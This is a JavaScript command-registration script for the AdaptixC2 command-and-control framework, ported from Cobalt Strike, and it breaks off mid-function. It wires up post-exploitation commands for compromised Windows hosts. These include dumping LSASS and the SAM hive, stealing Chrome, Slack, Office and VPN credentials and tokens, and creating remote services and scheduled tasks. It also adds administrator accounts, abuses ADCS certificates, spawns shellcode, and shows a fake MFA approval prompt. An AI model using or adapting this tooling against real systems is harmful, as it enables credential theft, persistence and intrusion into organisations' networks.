// ========================================
// Remote Operations BOF Extension for AdaptixC2
// Converted from Cobalt Strike .cna format
// ========================================

var metadata = {
    name: "Remote-BOF",
    description: "BOF implementations for Windows remote operations"
};

// ========================================
// Service Control Commands
// ========================================

var cmd_sc_description = ax.create_command("sc_description", "Sets the description of an existing service", "sc_description MyService \"Service Description\"");
cmd_sc_description.addArgString("svcname", true);
cmd_sc_description.addArgString("description", true);
cmd_sc_description.addArgString("hostname", "Remote hostname", "");
cmd_sc_description.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let description = parsed_json["description"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr,cstr", [hostname, svcname, description]);
    let bof_path = ax.script_dir() + "sc_description/sc_description." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set service description");
});

var cmd_sc_config = ax.create_command("sc_config", "Configures an existing service", "sc_config MyService C:\\\\Windows\\\\System32\\\\cmd.exe 1 3");
cmd_sc_config.addArgString("svcname", true);
cmd_sc_config.addArgString("binpath", true);
cmd_sc_config.addArgString("errormode", true);
cmd_sc_config.addArgString("startmode", true);
cmd_sc_config.addArgString("hostname", "Remote hostname", "");
cmd_sc_config.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let binpath = parsed_json["binpath"];
    let errormode = parseInt(parsed_json["errormode"]);
    let startmode = parseInt(parsed_json["startmode"]);
    let hostname = parsed_json["hostname"];

    if (errormode < 0 || errormode > 3) {
        throw new Error("Error mode must be 0-3");
    }
    if (startmode < 2 || startmode > 4) {
        throw new Error("Start mode must be 2-4");
    }

    let bof_params = ax.bof_pack("cstr,cstr,cstr,short,short", [hostname, svcname, binpath, errormode, startmode]);
    let bof_path = ax.script_dir() + "sc_config/sc_config." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Configure service");
});

var cmd_sc_failure = ax.create_command("sc_failure", "Changes the actions upon service failure", "sc_failure MyService 86400 \"\" \"\" 2 \"3/5000/2/800\"");
cmd_sc_failure.addArgString("svcname", true);
cmd_sc_failure.addArgString("resetperiod", true);
cmd_sc_failure.addArgString("rebootmsg", true);
cmd_sc_failure.addArgString("command", true);
cmd_sc_failure.addArgString("numactions", true);
cmd_sc_failure.addArgString("actions", true);
cmd_sc_failure.addArgString("hostname", "Remote hostname", "");
cmd_sc_failure.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let resetperiod = parseInt(parsed_json["resetperiod"]);
    let rebootmsg = parsed_json["rebootmsg"];
    let command = parsed_json["command"];
    let numactions = parseInt(parsed_json["numactions"]);
    let actions = parsed_json["actions"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr,int,cstr,cstr,short,cstr", [hostname, svcname, resetperiod, rebootmsg, command, numactions, actions]);
    let bof_path = ax.script_dir() + "sc_failure/sc_failure." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set service failure actions");
});

var cmd_sc_create = ax.create_command("sc_create", "Creates a new service", "sc_create MyService \"My Service\" C:\\\\Windows\\\\System32\\\\cmd.exe \"Description\" 1 3");
cmd_sc_create.addArgString("svcname", true);
cmd_sc_create.addArgString("displayname", true);
cmd_sc_create.addArgString("binpath", true);
cmd_sc_create.addArgString("description", true);
cmd_sc_create.addArgString("errormode", true);
cmd_sc_create.addArgString("startmode", true);
cmd_sc_create.addArgString("type", "Service type (1-4)", "3");
cmd_sc_create.addArgString("hostname", "Remote hostname", "");
cmd_sc_create.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let displayname = parsed_json["displayname"];
    let binpath = parsed_json["binpath"];
    let description = parsed_json["description"];
    let errormode = parseInt(parsed_json["errormode"]);
    let startmode = parseInt(parsed_json["startmode"]);
    let svctype = parseInt(parsed_json["type"]);
    let hostname = parsed_json["hostname"];

    if (errormode < 0 || errormode > 3) {
        throw new Error("Error mode must be 0-3");
    }
    if (startmode < 2 || startmode > 4) {
        throw new Error("Start mode must be 2-4");
    }

    let servicetypes = {"1": 0x02, "2": 0x01, "3": 0x10, "4": 0x20};
    let type_val = servicetypes[svctype.toString()] || 0x10;

    let bof_params = ax.bof_pack("cstr,cstr,cstr,cstr,cstr,short,short,short", [hostname, svcname, binpath, displayname, description, errormode, startmode, type_val]);
    let bof_path = ax.script_dir() + "sc_create/sc_create." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Create service");
});

var cmd_sc_delete = ax.create_command("sc_delete", "Deletes a service", "sc_delete MyService");
cmd_sc_delete.addArgString("svcname", true);
cmd_sc_delete.addArgString("hostname", "Remote hostname", "");
cmd_sc_delete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr", [hostname, svcname]);
    let bof_path = ax.script_dir() + "sc_delete/sc_delete." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Delete service");
});

var cmd_sc_stop = ax.create_command("sc_stop", "Stops a service", "sc_stop MyService");
cmd_sc_stop.addArgString("svcname", true);
cmd_sc_stop.addArgString("hostname", "Remote hostname", "");
cmd_sc_stop.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr", [hostname, svcname]);
    let bof_path = ax.script_dir() + "sc_stop/sc_stop." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Stop service");
});

var cmd_sc_start = ax.create_command("sc_start", "Starts a service", "sc_start MyService");
cmd_sc_start.addArgString("svcname", true);
cmd_sc_start.addArgString("hostname", "Remote hostname", "");
cmd_sc_start.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let svcname = parsed_json["svcname"];
    let hostname = parsed_json["hostname"];

    let bof_params = ax.bof_pack("cstr,cstr", [hostname, svcname]);
    let bof_path = ax.script_dir() + "sc_start/sc_start." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Start service");
});

// ========================================
// Registry Commands
// ========================================

var cmd_reg_set = ax.create_command("reg_set", "Creates or sets a registry key or value", "reg_set HKLM Software\\\\Test MyValue REG_SZ Data");
cmd_reg_set.addArgString("hive", true);
cmd_reg_set.addArgString("key", true);
cmd_reg_set.addArgString("value", true);
cmd_reg_set.addArgString("type", true);
cmd_reg_set.addArgString("data", true);
cmd_reg_set.addArgString("hostname", "Remote hostname", "");
cmd_reg_set.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let hive_str = parsed_json["hive"];
    let key = parsed_json["key"];
    let value = parsed_json["value"];
    let type_str = parsed_json["type"];
    let data = parsed_json["data"];

    let reghives = {"HKCR": 0, "HKCU": 1, "HKLM": 2, "HKU": 3};
    let regtypes = {"REG_SZ": 1, "REG_EXPAND_SZ": 2, "REG_BINARY": 3, "REG_DWORD": 4, "REG_MULTI_SZ": 7, "REG_QWORD": 11};

    if (!(hive_str in reghives)) {
        throw new Error("Invalid registry hive: " + hive_str);
    }
    if (!(type_str in regtypes)) {
        throw new Error("Invalid registry type: " + type_str);
    }

    let hive = reghives[hive_str];
    let type = regtypes[type_str];

    let bof_params;
    if (type_str === "REG_DWORD" || type_str === "REG_QWORD") {
        let value_packed = parseInt(data);
        bof_params = ax.bof_pack("cstr,int,cstr,cstr,int,int", [hostname, hive, key, value, type, value_packed]);
    } else if (type_str === "REG_BINARY") {
        let value_packed = ax.file_read(data);
        bof_params = ax.bof_pack("cstr,int,cstr,cstr,int,bytes", [hostname, hive, key, value, type, value_packed]);
    } else {
        bof_params = ax.bof_pack("cstr,int,cstr,cstr,int,cstr", [hostname, hive, key, value, type, data]);
    }

    let bof_path = ax.script_dir() + "reg_set/reg_set." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set registry value");
});

var cmd_reg_delete = ax.create_command("reg_delete", "Deletes the registry key or value", "reg_delete HKLM Software\\\\Test MyValue");
cmd_reg_delete.addArgString("hive", true);
cmd_reg_delete.addArgString("regpath", true);
cmd_reg_delete.addArgString("regvalue", "Value to delete", "");
cmd_reg_delete.addArgString("hostname", "Remote hostname", "");
cmd_reg_delete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let hive_str = parsed_json["hive"];
    let regpath = parsed_json["regpath"];
    let regvalue = parsed_json["regvalue"];

    let reghives = {"HKCR": 0, "HKCU": 1, "HKLM": 2, "HKU": 3};

    if (!(hive_str in reghives)) {
        throw new Error("Invalid registry hive: " + hive_str);
    }

    let hive = reghives[hive_str];
    let delkey = (regvalue === "") ? 1 : 0;

    let bof_params = ax.bof_pack("cstr,int,cstr,cstr,int", [hostname, hive, regpath, regvalue, delkey]);
    let bof_path = ax.script_dir() + "reg_delete/reg_delete." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Delete registry key/value");
});

var cmd_reg_save = ax.create_command("reg_save", "Saves the registry path to disk", "reg_save HKLM SAM C:\\\\temp\\\\sam.hive");
cmd_reg_save.addArgString("hive", true);
cmd_reg_save.addArgString("regpath", true);
cmd_reg_save.addArgString("fileout", true);
cmd_reg_save.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hive_str = parsed_json["hive"];
    let regpath = parsed_json["regpath"];
    let fileout = parsed_json["fileout"];

    let reghives = {"HKCR": 0, "HKCU": 1, "HKLM": 2, "HKU": 3};

    if (!(hive_str in reghives)) {
        throw new Error("Invalid registry hive: " + hive_str);
    }

    let hive = reghives[hive_str];

    let bof_params = ax.bof_pack("cstr,cstr,int", [regpath, fileout, hive]);
    let bof_path = ax.script_dir() + "reg_save/reg_save." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Save registry hive");
});

// ========================================
// Scheduled Task Commands
// ========================================

var cmd_schtaskscreate = ax.create_command("schtaskscreate", "Creates a scheduled task", "schtaskscreate \\\\MyTask SYSTEM CREATE task.xml  |  schtaskscreate \\\\MyTask PASSWORD CREATE task.xml -u CORP\\\\svc -p Pass123");
cmd_schtaskscreate.addArgString("taskpath", true);
cmd_schtaskscreate.addArgString("usermode", true);
cmd_schtaskscreate.addArgString("forcemode", true);
cmd_schtaskscreate.addArgString("xmlfile", true);
cmd_schtaskscreate.addArgString("hostname", "Remote hostname", "");
cmd_schtaskscreate.addArgFlagString("-u", "username", "Run-as user (USERMODE PASSWORD)", "");
cmd_schtaskscreate.addArgFlagString("-p", "password", "Run-as password (USERMODE PASSWORD)", "");
cmd_schtaskscreate.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let username = parsed_json["username"] || "";
    let password = parsed_json["password"] || "";
    let taskpath = parsed_json["taskpath"];
    let usermode = parsed_json["usermode"];
    let forcemode = parsed_json["forcemode"];
    let xmlfile = parsed_json["xmlfile"];

    let mode;
    if (usermode === "USER") mode = 0;
    else if (usermode === "SYSTEM") mode = 1;
    else if (usermode === "XML") mode = 2;
    else if (usermode === "PASSWORD") mode = 3;
    else {
        throw new Error("USERMODE must be USER, SYSTEM, XML, or PASSWORD");
    }
    if (mode === 3 && !username) {
        throw new Error("USERMODE PASSWORD needs -u <username> and -p <password>");
    }

    let force;
    if (forcemode === "CREATE") force = 0;
    else if (forcemode === "UPDATE") force = 1;
    else {
        throw new Error("FORCEMODE must be CREATE or UPDATE");
    }

    let xmldata = ax.file_read(xmlfile);
    if (xmldata.length === 0) {
        throw new Error("Failed to read XML file: " + xmlfile);
    }

    // Order matches the BOF: hostname, username, password, taskpath, xml, mode, force.
    let bof_params = ax.bof_pack("wstr,wstr,wstr,wstr,wstr,int,int", [hostname, username, password, taskpath, xmldata, mode, force]);
    let bof_path = ax.script_dir() + "schtaskscreate/schtaskscreate." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Create scheduled task");
});

var cmd_schtasksdelete = ax.create_command("schtasksdelete", "Deletes a scheduled task or folder", "schtasksdelete \\\\MyTask TASK");
cmd_schtasksdelete.addArgString("taskname", true);
cmd_schtasksdelete.addArgString("type", true);
cmd_schtasksdelete.addArgString("hostname", "Remote hostname", "");
cmd_schtasksdelete.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let taskname = parsed_json["taskname"];
    let type = parsed_json["type"];

    let isfolder;
    if (type === "TASK") isfolder = 0;
    else if (type === "FOLDER") isfolder = 1;
    else {
        throw new Error("TYPE must be TASK or FOLDER");
    }

    let bof_params = ax.bof_pack("wstr,wstr,int", [hostname, taskname, isfolder]);
    let bof_path = ax.script_dir() + "schtasksdelete/schtasksdelete." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Delete scheduled task");
});

var cmd_schtasksstop = ax.create_command("schtasksstop", "Stops a scheduled task", "schtasksstop \\\\MyTask");
cmd_schtasksstop.addArgString("taskname", true);
cmd_schtasksstop.addArgString("hostname", "Remote hostname", "");
cmd_schtasksstop.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let taskname = parsed_json["taskname"];

    let bof_params = ax.bof_pack("wstr,wstr", [hostname, taskname]);
    let bof_path = ax.script_dir() + "schtasksstop/schtasksstop." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Stop scheduled task");
});

var cmd_schtasksrun = ax.create_command("schtasksrun", "Runs a scheduled task", "schtasksrun \\\\MyTask");
cmd_schtasksrun.addArgString("taskname", true);
cmd_schtasksrun.addArgString("hostname", "Remote hostname", "");
cmd_schtasksrun.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let taskname = parsed_json["taskname"];

    let bof_params = ax.bof_pack("wstr,wstr", [hostname, taskname]);
    let bof_path = ax.script_dir() + "schtasksrun/schtasksrun." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Run scheduled task");
});

// ========================================
// Process Commands
// ========================================

var cmd_procdump = ax.create_command("procdump", "Dumps process to file", "procdump 1234 C:\\\\temp\\\\lsass.dmp");
cmd_procdump.addArgString("pid", true);
cmd_procdump.addArgString("fileout", true);
cmd_procdump.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);
    let fileout = parsed_json["fileout"];

    let bof_params = ax.bof_pack("int,wstr", [pid, fileout]);
    let bof_path = ax.script_dir() + "procdump/procdump." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Process dump");
});

var cmd_processlisthandles = ax.create_command("processlisthandles", "Lists open handles in process", "processlisthandles 1234");
cmd_processlisthandles.addArgString("pid", true);
cmd_processlisthandles.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("int", [pid]);
    let bof_path = ax.script_dir() + "ProcessListHandles/ProcessListHandles." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: List process handles");
});

var cmd_processdestroy = ax.create_command("processdestroy", "Closes handles in a process", "processdestroy 1234 0");
cmd_processdestroy.addArgString("pid", true);
cmd_processdestroy.addArgString("handleid", "Handle ID (0=all)", "0");
cmd_processdestroy.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);
    let handleid = parseInt(parsed_json["handleid"]);

    if (handleid < 0 || handleid > 65535) {
        throw new Error("HANDLEID must be 0-65535");
    }

    let bof_params = ax.bof_pack("int,int", [pid, handleid]);
    let bof_path = ax.script_dir() + "ProcessDestroy/ProcessDestroy." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Close process handles");
});

var cmd_suspend = ax.create_command("suspend", "Suspend a process", "suspend 1234");
cmd_suspend.addArgString("pid", true);
cmd_suspend.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("short,int", [1, pid]);
    let bof_path = ax.script_dir() + "suspendresume/suspendresume." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Suspend process");
});

var cmd_resume = ax.create_command("resume", "Resume a process", "resume 1234");
cmd_resume.addArgString("pid", true);
cmd_resume.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("short,int", [0, pid]);
    let bof_path = ax.script_dir() + "suspendresume/suspendresume." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Resume process");
});

// ========================================
// User Account Commands
// ========================================

var cmd_enableuser = ax.create_command("enableuser", "Enables a user account", "enableuser Administrator DOMAIN");
cmd_enableuser.addArgString("username", true);
cmd_enableuser.addArgString("domain", true);
cmd_enableuser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr", [domain, username]);
    let bof_path = ax.script_dir() + "enableuser/enableuser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Enable user account");
});

var cmd_setuserpass = ax.create_command("setuserpass", "Sets a user's password", "setuserpass Administrator P@ssw0rd DOMAIN");
cmd_setuserpass.addArgString("username", true);
cmd_setuserpass.addArgString("password", true);
cmd_setuserpass.addArgString("domain", true);
cmd_setuserpass.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let password = parsed_json["password"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr,wstr", [domain, username, password]);
    let bof_path = ax.script_dir() + "setuserpass/setuserpass." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Set user password");
});

var cmd_addusertogroup = ax.create_command("addusertogroup", "Add user to group", "addusertogroup jdoe Administrators \"\" DOMAIN");
cmd_addusertogroup.addArgString("username", true);
cmd_addusertogroup.addArgString("groupname", true);
cmd_addusertogroup.addArgString("server", true);
cmd_addusertogroup.addArgString("domain", true);
cmd_addusertogroup.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let groupname = parsed_json["groupname"];
    let server = parsed_json["server"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr,wstr,wstr", [domain, server, username, groupname]);
    let bof_path = ax.script_dir() + "addusertogroup/addusertogroup." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Add user to group");
});

var cmd_adduser = ax.create_command("adduser", "Add a new user", "adduser newuser P@ssw0rd");
cmd_adduser.addArgString("username", true);
cmd_adduser.addArgString("password", true);
cmd_adduser.addArgString("server", "Target server", "");
cmd_adduser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let password = parsed_json["password"];
    let server = parsed_json["server"];

    let bof_params = ax.bof_pack("wstr,wstr,wstr", [username, password, server]);
    let bof_path = ax.script_dir() + "adduser/adduser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Add user");
});

var cmd_unexpireuser = ax.create_command("unexpireuser", "Remove password expiration", "unexpireuser Administrator DOMAIN");
cmd_unexpireuser.addArgString("username", true);
cmd_unexpireuser.addArgString("domain", true);
cmd_unexpireuser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let username = parsed_json["username"];
    let domain = parsed_json["domain"];

    let bof_params = ax.bof_pack("wstr,wstr", [domain, username]);
    let bof_path = ax.script_dir() + "unexpireuser/unexpireuser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Unexpire user");
});

// ========================================
// Credential Extraction Commands
// ========================================

var cmd_chromekey = ax.create_command("chromekey", "Extract Chrome/Edge master key", "chromekey");
cmd_chromekey.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "chromeKey/chromeKey." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path}`, "Task: Extract Chrome key");
});

var cmd_slackkey = ax.create_command("slackkey", "Extract Slack master key", "slackkey");
cmd_slackkey.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "slackKey/slackKey." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path}`, "Task: Extract Slack key");
});

var cmd_office_tokens = ax.create_command("office_tokens", "Extract Office JWT tokens", "office_tokens 1234");
cmd_office_tokens.addArgString("pid", true);
cmd_office_tokens.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("int", [pid]);
    let bof_path = ax.script_dir() + "office_tokens/office_tokens." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Extract Office tokens");
});

var cmd_slack_cookie = ax.create_command("slack_cookie", "Extract Slack tokens from memory", "slack_cookie 1234");
cmd_slack_cookie.addArgString("pid", true);
cmd_slack_cookie.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pid = parseInt(parsed_json["pid"]);

    let bof_params = ax.bof_pack("int", [pid]);
    let bof_path = ax.script_dir() + "slack_cookie/slack_cookie." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Extract Slack cookie");
});

var cmd_global_unprotect = ax.create_command("global_unprotect", "Extract Global Protect VPN profiles", "global_unprotect");
cmd_global_unprotect.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "global_unprotect/global_unprotect." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path}`, "Task: Extract Global Protect VPN");
});

// ========================================
// Authentication Commands
// ========================================

var cmd_adcs_request = ax.create_command("adcs_request", "Request ADCS certificate", "adcs_request cert.domain.com\\\\CA");
cmd_adcs_request.addArgString("ca", true);
cmd_adcs_request.addArgString("template", "Certificate template", "");
cmd_adcs_request.addArgString("subject", "Subject DN", "");
cmd_adcs_request.addArgString("altname", "Alt subject DN", "");
cmd_adcs_request.addArgString("alturl", "SAN URL", "");
cmd_adcs_request.addArgString("install", "Install cert (0/1)", "0");
cmd_adcs_request.addArgString("machine", "Machine cert (0/1)", "0");
cmd_adcs_request.addArgString("app_policy", "Add app policy (0/1)", "0");
cmd_adcs_request.addArgString("dns", "DNS name (0/1)", "0");
cmd_adcs_request.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let ca = parsed_json["ca"];
    let template = parsed_json["template"];
    let subject = parsed_json["subject"];
    let altname = parsed_json["altname"];
    let alturl = parsed_json["alturl"];
    let install = parseInt(parsed_json["install"]);
    let machine = parseInt(parsed_json["machine"]);
    let app_policy = parseInt(parsed_json["app_policy"]);
    let dns = parseInt(parsed_json["dns"]);

    let bof_params = ax.bof_pack("wstr,wstr,wstr,wstr,wstr,short,short,short,short", [ca, template, subject, altname, alturl, install, machine, app_policy, dns]);
    let bof_path = ax.script_dir() + "adcs_request/adcs_request." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: ADCS certificate request");
});

var cmd_make_token_cert = ax.create_command("make_token_cert", "Make token from certificate", "make_token_cert /path/to/cert.pfx");
cmd_make_token_cert.addArgString("pfx_path", true);
cmd_make_token_cert.addArgString("password", "PFX password", "");
cmd_make_token_cert.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let pfx_path = parsed_json["pfx_path"];
    let password = parsed_json["password"];

    let cert_data = ax.file_read(pfx_path);
    if (cert_data.length === 0) {
        throw new Error("Failed to read PFX file: " + pfx_path);
    }

    let bof_params = ax.bof_pack("bytes,wstr", [cert_data, password]);
    let bof_path = ax.script_dir() + "make_token_cert/make_token_cert." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Make token from certificate");
});

var cmd_get_azure_token = ax.create_command("get_azure_token", "Get Azure OAuth token", "get_azure_token CLIENT_ID SCOPE 0");
cmd_get_azure_token.addArgString("client_id", true);
cmd_get_azure_token.addArgString("scope", true);
cmd_get_azure_token.addArgString("browser", true);
cmd_get_azure_token.addArgString("hint", "Email hint", "");
cmd_get_azure_token.addArgString("browser_path", "Browser path", "");
cmd_get_azure_token.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let client_id = parsed_json["client_id"];
    let scope = parsed_json["scope"];
    let browser = parseInt(parsed_json["browser"]);
    let hint = parsed_json["hint"];
    let browser_path = parsed_json["browser_path"];

    let bof_params = ax.bof_pack("cstr,cstr,int,cstr,cstr", [client_id, scope, browser, hint, browser_path]);
    let bof_path = ax.script_dir() + "get_azure_token/get_azure_token." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Get Azure token");
});

// ========================================
// Miscellaneous Commands
// ========================================

var cmd_get_priv = ax.create_command("get_priv", "Activate token privilege", "get_priv SeDebugPrivilege");
cmd_get_priv.addArgString("privilege", true);
cmd_get_priv.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let privilege = parsed_json["privilege"];

    let bof_params = ax.bof_pack("cstr", [privilege]);
    let bof_path = ax.script_dir() + "get_priv/get_priv." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Activate privilege");
});

var cmd_shutdown = ax.create_command("shutdown", "Shutdown or reboot system", "shutdown \"\" \"Rebooting\" 0 1 1");
cmd_shutdown.addArgString("hostname", true);
cmd_shutdown.addArgString("message", true);
cmd_shutdown.addArgString("time", true);
cmd_shutdown.addArgString("closeapps", true);
cmd_shutdown.addArgString("reboot", true);
cmd_shutdown.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"];
    let message = parsed_json["message"];
    let time = parseInt(parsed_json["time"]);
    let closeapps = parseInt(parsed_json["closeapps"]);
    let reboot = parseInt(parsed_json["reboot"]);

    if ((closeapps !== 0 && closeapps !== 1) || (reboot !== 0 && reboot !== 1)) {
        throw new Error("CLOSEAPPS and REBOOT must be 0 or 1");
    }

    let bof_params = ax.bof_pack("cstr,cstr,int,short,short", [hostname, message, time, closeapps, reboot]);
    let bof_path = ax.script_dir() + "shutdown/shutdown." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: System shutdown/reboot");
});

var cmd_shspawnas = ax.create_command("shspawnas", "Spawn as user with shellcode", "shspawnas DOMAIN username password /path/to/shellcode.bin");
cmd_shspawnas.addArgString("domain", true);
cmd_shspawnas.addArgString("username", true);
cmd_shspawnas.addArgString("password", true);
cmd_shspawnas.addArgString("shellcode_path", true);
cmd_shspawnas.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let domain = parsed_json["domain"];
    let username = parsed_json["username"];
    let password = parsed_json["password"];
    let shellcode_path = parsed_json["shellcode_path"];

    let shellcode = ax.file_read(shellcode_path);
    if (shellcode.length === 0) {
        throw new Error("Failed to read shellcode file: " + shellcode_path);
    }

    let bof_params = ax.bof_pack("wstr,wstr,wstr,bytes", [domain, username, password, shellcode]);
    let bof_path = ax.script_dir() + "shspawnas/shspawnas." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Spawn as user");
});

// ========================================
// Register Command Group
// ========================================

// ========================================
// Added from upstream (TrustedSec, 2026)
// ========================================

var cmd_disableuser = ax.create_command("disableuser", "Disables a user account", "disableuser jdoe CORP");
cmd_disableuser.addArgString("username", true);
cmd_disableuser.addArgString("domain", "Domain, or empty for a local account", "");
cmd_disableuser.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    // BOF reads domain/host first, then user name (same as enableuser).
    let bof_params = ax.bof_pack("wstr,wstr", [parsed_json["domain"] || "", parsed_json["username"]]);
    let bof_path = ax.script_dir() + "disableuser/disableuser." + ax.arch(id) + ".o";
    ax.execute_alias(id, cmdline, `execute bof ${bof_path} ${bof_params}`, "Task: Disable user account");
});

var cmd_ask_mfa = ax.create_command("ask_mfa", "Show a Microsoft Authenticator-style approval prompt with a number", "ask_mfa 42");
cmd_ask_mfa.addArgInt("number", true, "Number to display (0-99)");
cmd_ask_mfa.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let number = parsed_json["number"];
    if (!(number >= 0 && number <= 99)) {
        throw new Error("number must be between 0 and 99");
    }
